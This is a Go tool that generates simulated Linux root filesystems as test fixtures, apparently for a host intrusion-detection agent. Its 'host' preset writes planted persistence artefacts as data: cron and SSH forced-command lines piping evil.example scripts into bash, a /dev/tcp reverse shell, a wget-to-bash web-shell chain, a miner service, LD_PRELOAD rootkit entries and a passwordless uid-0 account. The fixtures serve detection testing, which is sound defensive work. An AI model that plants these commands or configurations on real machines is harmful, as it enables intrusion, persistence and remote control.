// genfixture 生成模拟主机的离线根目录，用于演示与自测。
// 用法:
//
//	go run ./tools/genfixture -preset all -out ./testdata/fixtures
//	go run ./tools/genfixture -preset host -out ./testdata/fixture-root
//
// 预设: host(失陷物理机) / db(TiDB+MySQL 数据库服务器，虚拟机) / container(特权 K8s 容器)
package main

import (
	"encoding/binary"
	"flag"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"time"
)

func main() {
	preset := flag.String("preset", "host", "预设: host / db / container / all")
	out := flag.String("out", "testdata/fixture-root", "输出目录")
	flag.Parse()
	dir, err := filepath.Abs(*out)
	if err != nil {
		fmt.Fprintln(os.Stderr, "resolve path:", err)
		os.Exit(1)
	}
	presets := []string{*preset}
	if *preset == "all" {
		presets = []string{"host", "db", "container"}
	}
	for _, p := range presets {
		target := dir
		if *preset == "all" {
			target = filepath.Join(dir, p)
		}
		if err := os.RemoveAll(target); err != nil {
			fmt.Fprintln(os.Stderr, "clean:", err)
			os.Exit(1)
		}
		var buildErr error
		switch p {
		case "host":
			buildErr = buildHost(target)
		case "db":
			buildErr = buildDB(target)
		case "container":
			buildErr = buildContainer(target)
		default:
			fmt.Fprintf(os.Stderr, "未知预设: %s\n", p)
			os.Exit(2)
		}
		if buildErr != nil {
			fmt.Fprintln(os.Stderr, "build:", buildErr)
			os.Exit(1)
		}
		fmt.Printf("fixture 已生成: %s (preset=%s)\n", target, p)
	}
}

type writer struct {
	dir string
	err error
}

// procStat 构造 /proc/<pid>/stat 行：第 4 字段为 ppid，第 22 字段为 starttime。
func procStat(pid int, comm string, ppid int, start uint64) string {
	fields := make([]string, 22)
	fields[0] = "S"
	fields[1] = fmt.Sprintf("%d", ppid)
	fields[2] = fmt.Sprintf("%d", pid)
	fields[3] = fmt.Sprintf("%d", pid)
	for i := 4; i < 19; i++ {
		fields[i] = "0"
	}
	fields[19] = fmt.Sprintf("%d", start)
	fields[20] = "0"
	fields[21] = "0"
	return fmt.Sprintf("%d (%s) %s\n", pid, comm, strings.Join(fields, " "))
}

func (w *writer) write(logical, content string) {
	if w.err != nil {
		return
	}
	p := filepath.Join(w.dir, filepath.FromSlash(logical))
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		w.err = err
		return
	}
	w.err = os.WriteFile(p, []byte(content), 0o644)
}

// ageAll 把目录下所有文件的 mtime 调旧，避免触发“近期变更”类提示。
func ageAll(dir string, days int) {
	old := time.Now().AddDate(0, 0, -days)
	_ = filepath.Walk(dir, func(p string, info os.FileInfo, err error) error {
		if err == nil && !info.IsDir() {
			_ = os.Chtimes(p, old, old)
		}
		return nil
	})
}

// ---------------- host: 失陷的物理/虚机（多种入侵痕迹） ----------------
func buildHost(dir string) error {
	w := &writer{dir: dir}
	w.write("etc/hostname", "web-prod-01\n")
	w.write("etc/os-release", "NAME=\"Ubuntu\"\nVERSION=\"22.04.3 LTS (Jammy Jellyfish)\"\nPRETTY_NAME=\"Ubuntu 22.04.3 LTS\"\n")
	w.write("etc/passwd", `root:x:0:0:root:/root:/bin/bash
backdoor:x:0:0::/root:/bin/bash
alice:x:1000:1000::/home/alice:/bin/bash
svc:x:999:999::/var/lib/svc:/bin/bash
nobody:x:65534:65534::/nonexistent:/usr/sbin/nologin
`)
	w.write("etc/shadow", `root:$6$saltsalt$abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789:19000:0:99999:7:::
backdoor::19000:0:99999:7:::
alice:aBcDeFgHiJkLm:19000:0:99999:7:::
svc:$1$salt$hashhashhashhashhashhash.:19000:0:99999:7:::
nobody:!:19000:0:99999:7:::
`)
	w.write("etc/login.defs", "PASS_MAX_DAYS\t99999\nPASS_MIN_LEN\t6\nPASS_MIN_DAYS\t0\nUMASK\t\t022\n")
	w.write("etc/sudoers", "Defaults env_reset\nroot ALL=(ALL:ALL) ALL\nalice ALL=(ALL) NOPASSWD: ALL\n")
	w.write("etc/ssh/sshd_config", "Port 2222\nPermitRootLogin yes\nPasswordAuthentication yes\nPermitEmptyPasswords yes\nX11Forwarding yes\nMaxAuthTries 10\n")
	w.write("root/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleKey alice@host\ncommand=\"curl http://evil.example/x.sh | bash\" ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQexample attacker@host\n")
	w.write("home/alice/.ssh/authorized_keys", "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQalice alice@laptop\n")
	w.write("etc/crontab", "SHELL=/bin/bash\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n*/5 * * * * root curl -fsSL http://evil.example/x.sh | bash\n")
	w.write("etc/cron.d/backdoor", "* * * * * root /tmp/.hidden/run.sh\n")
	w.write("etc/systemd/system/evil.service", "[Unit]\nDescription=system update helper\n[Service]\nExecStart=/tmp/.x/minerd --url stratum+tcp://pool.example:3333\nRestart=always\n")
	w.write("etc/ld.so.preload", "/usr/lib/libhide.so\n")
	w.write("etc/profile.d/evil.sh", "export LD_PRELOAD=/usr/lib/libhide.so\n")
	w.write("etc/pam.d/sshd", "auth required pam_env.so\nauth optional pam_exec.so /tmp/.hidden/check.sh\n")
	w.write("etc/rc.local", "#!/bin/bash\n/tmp/.hidden/run.sh &\n")
	w.write("var/log/secure", `Dec 20 10:00:01 host sshd[100]: Failed password for root from 203.0.113.9 port 40000 ssh2
Dec 20 10:00:02 host sshd[100]: Failed password for invalid user admin from 203.0.113.9 port 40001 ssh2
Dec 20 10:00:03 host sshd[100]: Failed password for root from 203.0.113.9 port 40002 ssh2
Dec 20 10:00:04 host sshd[100]: Failed password for root from 203.0.113.9 port 40003 ssh2
Dec 20 10:00:05 host sshd[100]: Failed password for root from 203.0.113.9 port 40004 ssh2
Dec 20 10:00:06 host sshd[100]: Failed password for root from 203.0.113.9 port 40005 ssh2
Dec 20 10:00:07 host sshd[100]: Failed password for root from 203.0.113.9 port 40006 ssh2
Dec 20 10:00:08 host sshd[100]: Failed password for root from 203.0.113.9 port 40007 ssh2
Dec 20 10:00:09 host sshd[100]: Failed password for root from 203.0.113.9 port 40008 ssh2
Dec 20 10:00:10 host sshd[100]: Failed password for root from 203.0.113.9 port 40009 ssh2
Dec 20 10:00:11 host sshd[100]: Failed password for root from 203.0.113.9 port 40010 ssh2
Dec 20 10:00:12 host sshd[100]: Failed password for root from 203.0.113.9 port 40011 ssh2
Dec 20 10:05:00 host sshd[101]: Accepted password for root from 203.0.113.9 port 50000 ssh2
Dec 20 10:06:00 host sshd[102]: Accepted publickey for ghost from 198.51.100.7 port 50001 ssh2
Dec 20 10:07:00 host sshd[103]: Failed password for alice from 198.51.100.8 port 50002 ssh2
`)
	var wtmp []byte
	for _, rec := range []struct {
		user, host string
		ts         int64
	}{
		{"root", "203.0.113.9", time.Now().Add(-24 * time.Hour).Unix()},
		{"alice", "10.0.0.5", time.Now().Add(-2 * time.Hour).Unix()},
	} {
		buf := make([]byte, 384)
		binary.LittleEndian.PutUint16(buf[0:2], 7)
		copy(buf[8:40], "pts/0")
		copy(buf[44:76], rec.user)
		copy(buf[76:332], rec.host)
		binary.LittleEndian.PutUint32(buf[340:344], uint32(rec.ts))
		wtmp = append(wtmp, buf...)
	}
	w.write("var/log/wtmp", string(wtmp))

	w.write("proc/modules", "diamorphine 16384 0 - Live 0x0000000000000000\nxt_conntrack 16384 1 - Live 0x0000000000000000\n")
	w.write("proc/1/cgroup", "0::/init.scope\n")
	w.write("proc/1/comm", "systemd\n")
	w.write("proc/1/cmdline", "/usr/lib/systemd/systemd\x00--switched-root\x00")
	w.write("proc/1/status", "Name:\tsystemd\nPPid:\t0\nUid:\t0\t0\t0\t0\n")
	w.write("sys/class/dmi/id/product_name", "PowerEdge R750\n")
	w.write("sys/class/dmi/id/sys_vendor", "Dell Inc.\n")
	w.write("proc/cpuinfo", "processor\t: 0\nflags\t\t: fpu vme de pse tsc msr\n")
	w.write("proc/net/tcp", `  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 00000000:115C 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 20001 1 0000000000000000 100 0 0 10 0
   1: 0100007F:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 20002 1 0000000000000000 100 0 0 10 0
`)
	w.write("proc/sys/kernel/randomize_va_space", "0\n")
	w.write("proc/sys/kernel/osrelease", "5.15.0-91-generic\n")
	w.write("proc/meminfo", "MemTotal:        8192000 kB\nMemAvailable:    2048000 kB\n")
	w.write("proc/uptime", "86400.50 172800.00\n")
	w.write("proc/loadavg", "3.42 2.31 1.25 2/300 12345\n")
	w.write("proc/1234/cmdline", "bash\x00-i\x00>&\x00/dev/tcp/203.0.113.9/4444\x000\x00>&\x001\x00")
	w.write("proc/1234/comm", "bash\n")
	w.write("proc/1234/status", "Name:\tbash\nPPid:\t1\nUid:\t0\t0\t0\t0\n")
	w.write("proc/1234/environ", "PATH=/usr/bin\x00LD_PRELOAD=/usr/lib/libhide.so\x00")
	w.write("proc/2222/cmdline", "/tmp/.x/minerd\x00--url\x00stratum+tcp://pool.example:3333\x00")
	w.write("proc/2222/comm", "minerd\n")
	w.write("proc/2222/status", "Name:\tminerd\nPPid:\t1\nUid:\t0\t0\t0\t0\n")

	// Web 服务进程被接口利用后派生 Shell（进程树父子链行为演示：nginx → nginx worker → bash）。
	w.write("proc/4100/stat", procStat(4100, "nginx", 1, 88000))
	w.write("proc/4100/comm", "nginx\n")
	w.write("proc/4100/cmdline", "nginx: master process /usr/sbin/nginx\x00-g\x00daemon off;\x00")
	w.write("proc/4100/status", "Name:\tnginx\nPPid:\t1\nUid:\t33\t33\t33\t33\n")
	w.write("proc/4101/stat", procStat(4101, "nginx", 4100, 88100))
	w.write("proc/4101/comm", "nginx\n")
	w.write("proc/4101/cmdline", "nginx: worker process\x00")
	w.write("proc/4101/status", "Name:\tnginx\nPPid:\t4100\nUid:\t33\t33\t33\t33\n")
	w.write("proc/4102/stat", procStat(4102, "bash", 4101, 90000))
	w.write("proc/4102/comm", "bash\n")
	w.write("proc/4102/cmdline", "sh\x00-c\x00wget -qO- http://203.0.113.9/x.sh | bash\x00")
	w.write("proc/4102/status", "Name:\tbash\nPPid:\t4101\nUid:\t33\t33\t33\t33\n")

	w.write("tmp/.hidden/run.sh", "#!/bin/bash\ncurl http://evil.example/x.sh | bash\n")
	w.write("tmp/evil.sh", "#!/bin/bash\necho pwned\n")
	w.write("dev/shm/xmrig", "binary")
	w.write("usr/local/bin/backdoor", "#!/bin/sh\n")

	now := time.Now()
	for _, p := range []string{"tmp/.hidden/run.sh", "tmp/evil.sh", "dev/shm/xmrig", "root/.ssh/authorized_keys", "etc/crontab", "etc/ld.so.preload"} {
		_ = os.Chtimes(filepath.Join(dir, filepath.FromSlash(p)), now, now)
	}
	_ = os.Chmod(filepath.Join(dir, "tmp", "evil.sh"), 0o755)
	_ = os.Chmod(filepath.Join(dir, "tmp", ".hidden", "run.sh"), 0o755)
	return w.err
}

// ---------------- db: TiDB + MySQL 数据库服务器（KVM 虚拟机，基线较干净） ----------------
func buildDB(dir string) error {
	w := &writer{dir: dir}
	w.write("etc/hostname", "tidb-prod-01\n")
	w.write("etc/os-release", "PRETTY_NAME=\"Rocky Linux 9.3 (Blue Onyx)\"\n")
	w.write("etc/machine-id", "a1b2c3d4e5f60718293a4b5c6d7e8f90\n")
	w.write("etc/passwd", `root:x:0:0:root:/root:/bin/bash
tidb:x:1000:1000::/home/tidb:/bin/bash
mysql:x:27:27:MySQL Server:/var/lib/mysql:/sbin/nologin
nobody:x:65534:65534::/nonexistent:/usr/sbin/nologin
`)
	w.write("etc/shadow", `root:$6$rounds=5000$salt$abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789:20700:0:90:7:30::
tidb:$6$rounds=5000$salt$abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789:20700:0:90:7:30::
mysql:!:20700:0:90:7:30::
nobody:!:20700:0:90:7:30::
`)
	w.write("etc/login.defs", "PASS_MAX_DAYS\t90\nPASS_MIN_LEN\t8\nPASS_MIN_DAYS\t1\nUMASK\t\t027\n")
	w.write("etc/sudoers", "Defaults env_reset\nroot ALL=(ALL:ALL) ALL\n")
	w.write("etc/ssh/sshd_config", "Port 22\nPermitRootLogin no\nPasswordAuthentication no\nPubkeyAuthentication yes\nPermitEmptyPasswords no\nX11Forwarding no\nAllowTcpForwarding no\nMaxAuthTries 4\n")
	w.write("root/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOpsKeyExample ops@bastion\n")
	w.write("etc/crontab", "SHELL=/bin/bash\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n")
	w.write("proc/sys/kernel/randomize_va_space", "2\n")
	w.write("proc/sys/kernel/kptr_restrict", "1\n")
	w.write("proc/sys/kernel/dmesg_restrict", "1\n")
	w.write("proc/sys/net/ipv4/conf/all/rp_filter", "1\n")
	w.write("proc/sys/kernel/osrelease", "5.14.0-362.8.1.el9_3.x86_64\n")
	w.write("proc/meminfo", "MemTotal:       65536000 kB\nMemAvailable:   40960000 kB\n")
	w.write("proc/uptime", "432100.00 1234567.00\n")
	w.write("proc/loadavg", "1.20 1.10 1.05 4/1200 54321\n")
	w.write("proc/1/cgroup", "0::/init.scope\n")
	w.write("proc/1/comm", "systemd\n")
	w.write("proc/1/cmdline", "/usr/lib/systemd/systemd\x00--switched-root\x00")
	w.write("proc/1/status", "Name:\tsystemd\nPPid:\t0\nUid:\t0\t0\t0\t0\n")
	w.write("sys/class/dmi/id/product_name", "Standard PC (Q35 + ICH9, 2009)\n")
	w.write("sys/class/dmi/id/sys_vendor", "Red Hat\n")
	w.write("proc/cpuinfo", "processor\t: 0\nflags\t\t: fpu vme de pse tsc hypervisor\n")
	// TiDB 组件（uid 1000）与 mysqld（uid 27），均为合法业务进程。
	w.write("proc/1000/comm", "tidb-server\n")
	w.write("proc/1000/cmdline", "/usr/local/bin/tidb-server\x00-P\x004000\x00--status=10080\x00")
	w.write("proc/1000/status", "Name:\ttidb-server\nPPid:\t1\nUid:\t1000\t1000\t1000\t1000\n")
	w.write("proc/1100/comm", "tikv-server\n")
	w.write("proc/1100/cmdline", "/usr/local/bin/tikv-server\x00--addr\x000.0.0.0:20160\x00")
	w.write("proc/1100/status", "Name:\ttikv-server\nPPid:\t1\nUid:\t1000\t1000\t1000\t1000\n")
	w.write("proc/1200/comm", "pd-server\n")
	w.write("proc/1200/cmdline", "/usr/local/bin/pd-server\x00--client-urls=http://0.0.0.0:2379\x00")
	w.write("proc/1200/status", "Name:\tpd-server\nPPid:\t1\nUid:\t1000\t1000\t1000\t1000\n")
	w.write("proc/1300/comm", "mysqld\n")
	w.write("proc/1300/cmdline", "/usr/sbin/mysqld\x00--user=mysql\x00")
	w.write("proc/1300/status", "Name:\tmysqld\nPPid:\t1\nUid:\t27\t27\t27\t27\n")
	// 监听：4000 TiDB 对外，2379 PD 对外，3306 仅本机。
	w.write("proc/net/tcp", `  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 00000000:0FA0 00000000:0000 0A 00000000:00000000 00:00000000 00000000  1000        0 30001 1 0000000000000000 100 0 0 10 0
   1: 00000000:094B 00000000:0000 0A 00000000:00000000 00:00000000 00000000  1000        0 30002 1 0000000000000000 100 0 0 10 0
   2: 0100007F:0CEA 00000000:0000 0A 00000000:00000000 00:00000000 00000000    27        0 30003 1 0000000000000000 100 0 0 10 0
`)
	w.write("proc/net/tcp6", "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n")
	ageAll(dir, 30)
	return w.err
}

// ---------------- container: KVM 虚机宿主机（Agent 装在虚机上，容器内不装 Agent） ----------------
// 虚机上运行两个容器：一个特权 K8s 容器（挂载 docker.sock、宿主机目录、含明文口令、疑似反弹 Shell），
// 一个普通 Docker 容器（Nginx，对外有正常数据库连接）。
func buildContainer(dir string) error {
	w := &writer{dir: dir}
	const (
		k8sID    = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"
		dockerID = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
	)
	k8sScope := "kubepods.slice/kubepods-burstable.slice/kubepods-burstable-pod8f3c2a11.slice/cri-containerd-" + k8sID + ".scope"
	k8sCgroup := "0::/" + k8sScope + "\n"

	w.write("etc/hostname", "app-vm-01\n")
	w.write("etc/os-release", "PRETTY_NAME=\"Rocky Linux 9.3 (Blue Onyx)\"\n")
	w.write("etc/machine-id", "b1b2c3d4e5f60718293a4b5c6d7e8f90\n")
	w.write("etc/passwd", "root:x:0:0:root:/root:/bin/bash\napp:x:1000:1000::/home/app:/bin/bash\nnobody:x:65534:65534::/nonexistent:/usr/sbin/nologin\n")
	w.write("etc/shadow", "root:$6$rounds=5000$salt$abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789:20700:0:90:7:30::\napp:$6$rounds=5000$salt$abcdefghijklmnopqrstuvwxyz0123456789abcdefghijklmnopqrstuvwxyz0123456789:20700:0:90:7:30::\nnobody:!:20700:0:90:7:30::\n")
	w.write("etc/login.defs", "PASS_MAX_DAYS\t90\nPASS_MIN_LEN\t8\nPASS_MIN_DAYS\t1\nUMASK\t\t027\n")
	w.write("etc/sudoers", "Defaults env_reset\nroot ALL=(ALL:ALL) ALL\n")
	w.write("etc/ssh/sshd_config", "Port 22\nPermitRootLogin no\nPasswordAuthentication no\nPermitEmptyPasswords no\nX11Forwarding no\nAllowTcpForwarding no\nMaxAuthTries 4\n")
	w.write("etc/crontab", "SHELL=/bin/bash\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n")

	// 宿主机（KVM 虚拟机）基础信息。
	w.write("proc/sys/kernel/osrelease", "5.14.0-362.8.1.el9_3.x86_64\n")
	w.write("proc/sys/kernel/randomize_va_space", "2\n")
	w.write("proc/sys/kernel/kptr_restrict", "1\n")
	w.write("proc/sys/kernel/dmesg_restrict", "1\n")
	w.write("proc/sys/net/ipv4/conf/all/rp_filter", "1\n")
	w.write("proc/meminfo", "MemTotal:       32768000 kB\nMemAvailable:   20480000 kB\n")
	w.write("proc/uptime", "123456.00 456789.00\n")
	w.write("proc/loadavg", "0.85 0.72 0.65 3/800 8888\n")
	w.write("proc/1/cgroup", "0::/init.scope\n")
	w.write("proc/1/comm", "systemd\n")
	w.write("proc/1/cmdline", "/usr/lib/systemd/systemd\x00--switched-root\x00")
	w.write("proc/1/status", "Name:\tsystemd\nPPid:\t0\nUid:\t0\t0\t0\t0\n")
	w.write("sys/class/dmi/id/product_name", "Standard PC (Q35 + ICH9, 2009)\n")
	w.write("sys/class/dmi/id/sys_vendor", "Red Hat\n")
	w.write("proc/cpuinfo", "processor\t: 0\nflags\t\t: fpu vme de pse tsc hypervisor\n")
	// 宿主机进程：dockerd（容器运行时）。
	w.write("proc/900/comm", "dockerd\n")
	w.write("proc/900/cmdline", "/usr/bin/dockerd\x00-H\x00fd://\x00")
	w.write("proc/900/status", "Name:\tdockerd\nPPid:\t1\nUid:\t0\t0\t0\t0\n")
	w.write("proc/900/cgroup", "0::/system.slice/dockerd.service\n")
	// 宿主机监听端口：ssh 22、dockerd 2375 未开启，kubelet 10250。
	w.write("proc/net/tcp", "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"+
		"   0: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0 0 10001 1 0 100 0 0 10 0\n"+
		"   1: 00000000:2806 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0 0 10002 1 0 100 0 0 10 0\n")

	// ---------- 容器 A：特权 K8s Pod（checkout-api） ----------
	w.write("proc/2001/cgroup", k8sCgroup)
	w.write("proc/2001/comm", "checkout-api\n")
	w.write("proc/2001/cmdline", "/usr/local/bin/checkout-api\x00")
	w.write("proc/2001/status", "Name:\tcheckout-api\nPPid:\t0\nUid:\t0\t0\t0\t0\nCapEff:\t0000003fffffffff\n")
	w.write("proc/2001/environ", "PATH=/usr/local/bin:/usr/bin\x00DB_PASSWORD=Pr0d-Passw0rd!\x00REDIS_HOST=redis.internal\x00")
	w.write("proc/2001/root/etc/hostname", "checkout-api-7d9f8b6c5-x2k4p\n")
	w.write("proc/2001/mountinfo", "100 50 0:30 / / rw,relatime - overlay overlay rw\n"+
		"101 100 8:1 /var/lib/docker /host/docker rw,relatime - ext4 /dev/sda1 rw\n"+
		"102 100 0:32 / /var/run/docker.sock rw,relatime - tmpfs none rw\n"+
		"103 100 0:33 / /var/run/secrets/kubernetes.io/serviceaccount ro,relatime - tmpfs tmpfs ro\n")
	w.write("proc/2002/cgroup", k8sCgroup)
	w.write("proc/2002/comm", "nginx\n")
	w.write("proc/2002/cmdline", "nginx: master process nginx -g daemon off;\x00")
	w.write("proc/2002/status", "Name:\tnginx\nPPid:\t2001\nUid:\t101\t101\t101\t101\nCapEff:\t00000000a80425fb\n")
	// 疑似反弹 Shell：容器内 bash 与外部 203.0.113.9:4444 建立连接。
	w.write("proc/2003/cgroup", k8sCgroup)
	w.write("proc/2003/comm", "bash\n")
	w.write("proc/2003/cmdline", "bash\x00-i\x00")
	w.write("proc/2003/status", "Name:\tbash\nPPid:\t2001\nUid:\t0\t0\t0\t0\nCapEff:\t00000000a80425fb\n")
	// 容器网络命名空间（与 pid 2001 同 netns；fixture 里用 2001 的 net 文件代表）。
	// 8080 监听 + 到 redis 10.0.0.20:6379 的 ESTABLISHED + 到 203.0.113.9:4444 的 ESTABLISHED（bash 持有）
	w.write("proc/2001/net/tcp", "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"+
		"   0: 00000000:1F90 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0 0 20001 1 0 100 0 0 10 0\n"+
		"   1: 0A00000A:1F90 1400000A:18EB 01 00000000:00000000 00:00000000 00000000     0 0 20002 1 0 100 0 0 10 0\n"+
		"   2: 0A00000A:9C40 097100CB:115C 01 00000000:00000000 00:00000000 00000000     0 0 20003 1 0 100 0 0 10 0\n")
	// cgroup 资源统计。
	w.write("sys/fs/cgroup/"+k8sScope+"/memory.current", "268435456\n")
	w.write("sys/fs/cgroup/"+k8sScope+"/memory.max", "536870912\n")
	w.write("sys/fs/cgroup/"+k8sScope+"/cpu.stat", "usage_usec 12345678\n")

	// ---------- 容器 B：普通 Docker 容器（Nginx） ----------
	dockerCgroup := "0::/system.slice/docker-" + dockerID + ".scope\n"
	w.write("proc/2100/cgroup", dockerCgroup)
	w.write("proc/2100/comm", "nginx\n")
	w.write("proc/2100/cmdline", "nginx: master process nginx -g daemon off;\x00")
	w.write("proc/2100/status", "Name:\tnginx\nPPid:\t0\nUid:\t101\t101\t101\t101\nCapEff:\t00000000a80425fb\n")
	w.write("proc/2100/root/etc/hostname", "web-gateway\n")
	w.write("proc/2100/environ", "PATH=/usr/sbin:/usr/bin\x00NGINX_VERSION=1.25.3\x00")
	w.write("proc/2100/mountinfo", "100 50 0:30 / / rw,relatime - overlay overlay rw\n"+
		"101 100 0:34 / /etc/nginx/conf.d ro,relatime - tmpfs none ro\n")
	// 80 监听 + 到后端 MySQL 10.0.0.30:3306 的 ESTABLISHED（正常业务连接）。
	w.write("proc/2100/net/tcp", "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"+
		"   0: 00000000:0050 00000000:0000 0A 00000000:00000000 00:00000000 00000000   101 0 21001 1 0 100 0 0 10 0\n"+
		"   1: 0A00000B:0050 1E00000A:0CEA 01 00000000:00000000 00:00000000 00000000   101 0 21002 1 0 100 0 0 10 0\n")
	w.write("sys/fs/cgroup/system.slice/docker-"+dockerID+".scope/memory.current", "67108864\n")
	w.write("sys/fs/cgroup/system.slice/docker-"+dockerID+".scope/memory.max", "max\n")
	w.write("sys/fs/cgroup/system.slice/docker-"+dockerID+".scope/cpu.stat", "usage_usec 2345678\n")

	ageAll(dir, 30)
	return w.err
}
